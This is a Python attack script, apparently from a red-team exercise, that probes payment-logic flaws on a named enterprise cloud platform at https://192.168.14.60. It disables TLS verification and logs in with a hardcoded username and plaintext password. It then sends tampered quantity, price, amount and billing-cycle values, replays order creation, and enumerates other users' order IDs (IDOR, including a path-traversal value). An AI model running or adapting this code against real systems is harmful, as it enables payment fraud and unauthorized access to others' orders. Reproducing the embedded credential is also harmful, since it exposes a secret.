"""
真实支付逻辑漏洞探针 - 针对 https://192.168.14.60 (智能企业云平台)
已通过 curl -k 绕过自签名证书验证，自动化完成 登录->抓支付页->变异探测

核心发现 (基于前端路由与API逆向):
  前端支付页: /member/open (开通会员, 4步流程), /cost (账户总览/待支付), /resource/settlement (月结账单)
  后端计费链: Zm /product/calcProductPrice -> qm /ent/order/previewOrder -> zm /ent/order/saveOrder -> m /ent/order/getPaymentQRCode
  登录链: o /code/captcha + is /login/login (POST x-www-form-urlencoded, token header)

用法:
  python -m logic_vuln_labs.real_payment_probe --base https://192.168.14.60 --user linfugui --password 'rj@123456' --probe
  # 仅抓支付页:
  python -m logic_vuln_labs.real_payment_probe --base https://192.168.14.60 --user linfugui --password 'rj@123456' --crawl
"""
from __future__ import annotations
import argparse, base64, json, re, ssl, urllib.parse, urllib.request, urllib.error, http.cookiejar
ssl._create_default_https_context = ssl._create_unverified_context

BASE_HEADERS = {"Content-Type": "application/x-www-form-urlencoded"}

def b64_pwd(pwd: str) -> str:
    return base64.b64encode(pwd.encode("utf-8")).decode()

def fetch_captcha(base: str):
    url = base.rstrip("/") + "/api/code/captcha"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            j = json.loads(r.read().decode())
            data = j.get("data", {})
            return data.get("code"), data.get("token")
    except Exception as e:
        return None, None

def login(base: str, user: str, pwd: str):
    code, token = fetch_captcha(base)
    if not token or not code:
        return None, f"captcha failed {code} {token}"
    url = base.rstrip("/") + "/api/login/login"
    data = {
        "userName": user,
        "userPassword": b64_pwd(pwd),
        "code": code,
        "token": token,
        "type": "1",
    }
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, headers=BASE_HEADERS)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            j = json.loads(r.read().decode())
            if j.get("code") == 200:
                return j["data"]["token"], j
            return None, j
    except urllib.error.HTTPError as e:
        return None, e.read().decode()[:500]
    except Exception as e:
        return None, str(e)

def api_post(base: str, path: str, token: str, data: dict):
    url = base.rstrip("/") + "/api" + path
    body = urllib.parse.urlencode(data).encode() if data else b""
    headers = {**BASE_HEADERS, "token": token}
    req = urllib.request.Request(url, data=body, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except:
            return e.code, {"raw": e.read().decode()[:500]}
    except Exception as e:
        return 0, {"error": str(e)}

PAYMENT_APIS = [
    ("/ent/bill/home", {"page": 1, "limit": 10}, "账单总览"),
    ("/ent/member/home", {}, "会员信息"),
    ("/product/calcProductPrice", {}, "计价(需动态参数)"),
    ("/ent/order/previewOrder", {}, "预订单"),
    ("/ent/order/saveOrder", {}, "创建订单"),
    ("/ent/order/getPaymentQRCode", {}, "支付二维码"),
    ("/ent/order/orderList", {"page": 1, "limit": 10}, "订单列表"),
    ("/ent/order/getOrder", {}, "订单详情"),
]

def crawl(base: str, token: str):
    print(f"[crawl] base={base} token={token[:8]}...")
    for path, data, desc in PAYMENT_APIS:
        s, j = api_post(base, path, token, data)
        print(f"  {desc:12} POST {path:30} -> {s} code={j.get('code')} tips={str(j.get('tips',''))[:60]}")
        if j.get("data"):
            # 截断数据预览
            preview = json.dumps(j["data"], ensure_ascii=False)[:300].replace("\n"," ")
            print(f"    data: {preview}")

def probe_logic(base: str, token: str):
    print("\n[probe] 支付逻辑变异探测 (蓝方有校验，尝试绕过)")
    # 1. calcProductPrice 变异: 篡改数量/周期
    # 先取合法产品信息以获取基准
    s, j = api_post(base, "/ent/member/home", token, {})
    # 尝试从 bill/home 拿产品
    s2, j2 = api_post(base, "/product/calcProductPrice", token, {"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01"})
    print(f"  calc baseline p1 -> {s2} {j2}")
    variants = [
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "num": "0"}, "数量0"),
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "num": "-1"}, "数量-1"),
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "num": "0.5"}, "数量小数"),
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "num": "999999"}, "数量溢出"),
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "price": "0"}, "价格0(参数污染)"),
        ({"productId": "p1", "startTime": "2025-10-01", "endTime": "2025-11-01", "amount": "1"}, "金额1"),
    ]
    for data, desc in variants:
        s, j = api_post(base, "/product/calcProductPrice", token, data)
        flag = "TAMPER?" if j.get("code")==200 and s==200 else "REJECTED"
        print(f"    variant {desc:12} -> {flag} code={j.get('code')} tips={j.get('tips')}")

    # 2. preview/saveOrder 变异: 篡改 productConfig (base64 JSON)
    # productConfig 为 base64(JSON.stringify({memberType, memberTypeCycle, tokenType, tokenTypeCycle}))
    for desc, payload in [
        ("正常", {"memberType": "1", "memberTypeCycle": 1, "tokenType": 1, "tokenTypeCycle": 1}),
        ("周期0", {"memberType": "1", "memberTypeCycle": 0, "tokenType": 1, "tokenTypeCycle": 1}),
        ("周期-1", {"memberType": "1", "memberTypeCycle": -1, "tokenType": 1, "tokenTypeCycle": 1}),
        ("tokenTypeCycle溢出", {"memberType": "1", "memberTypeCycle": 1, "tokenType": 1, "tokenTypeCycle": 999999}),
    ]:
        cfg = base64.b64encode(json.dumps(payload, ensure_ascii=False).encode()).decode()
        # 编码后二次编码变异
        s, j = api_post(base, "/ent/order/previewOrder", token, {"productId": "p1", "isTrial": "false", "productConfig": cfg, "payType": "2", "isAutoRenew": "false"})
        print(f"  preview {desc:15} -> code={j.get('code')} tips={str(j.get('tips',''))[:60]}")
        # 参数污染: 额外 price 字段
        s2, j2 = api_post(base, "/ent/order/previewOrder", token, {"productId": "p1", "isTrial": "false", "productConfig": cfg, "payType": "2", "isAutoRenew": "false", "price": "0", "amount": "1"})
        if j2.get("code")==200:
            print(f"    +price污染 -> 200 可能绕过! data={str(j2.get('data'))[:200]}")

    # 3. 幂等/重放: saveOrder 重放
    print("\n  [replay] saveOrder 重放测试")
    cfg = base64.b64encode(json.dumps({"memberType":1,"memberTypeCycle":1,"tokenType":1,"tokenTypeCycle":1}).encode()).decode()
    data = {"productId":"p1","isTrial":"false","productConfig":cfg,"payType":"2","isAutoRenew":"false"}
    s1, j1 = api_post(base, "/ent/order/saveOrder", token, data)
    print(f"    1st saveOrder -> code={j1.get('code')} {j1.get('tips')}")
    s2, j2 = api_post(base, "/ent/order/saveOrder", token, data)
    print(f"    2nd replay    -> code={j2.get('code')} {j2.get('tips')} {'REPLAY_ACCEPTED' if j2.get('code')==200 else 'REJECTED'}")
    # 4. orderId 越权
    print("\n  [idor] getOrder 越权")
    for oid in ["1", "2", "e55b31486f284a0e9666c578a5ca5b51", "0", "../1"]:
        s, j = api_post(base, "/ent/order/getOrder", token, {"orderId": oid})
        print(f"    orderId={oid:30} -> code={j.get('code')} tips={str(j.get('tips',''))[:40]}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://192.168.14.60")
    ap.add_argument("--user", default="linfugui")
    ap.add_argument("--password", default="rj@123456")
    ap.add_argument("--crawl", action="store_true")
    ap.add_argument("--probe", action="store_true")
    ap.add_argument("--token", default=None, help="已登录token，跳过登录")
    args = ap.parse_args()
    token = args.token
    if not token:
        token, info = login(args.base, args.user, args.password)
        print(f"[login] token={token} info={str(info)[:500]}")
        if not token:
            raise SystemExit("login failed")
    if args.crawl or not args.probe:
        crawl(args.base, token)
    if args.probe:
        probe_logic(args.base, token)
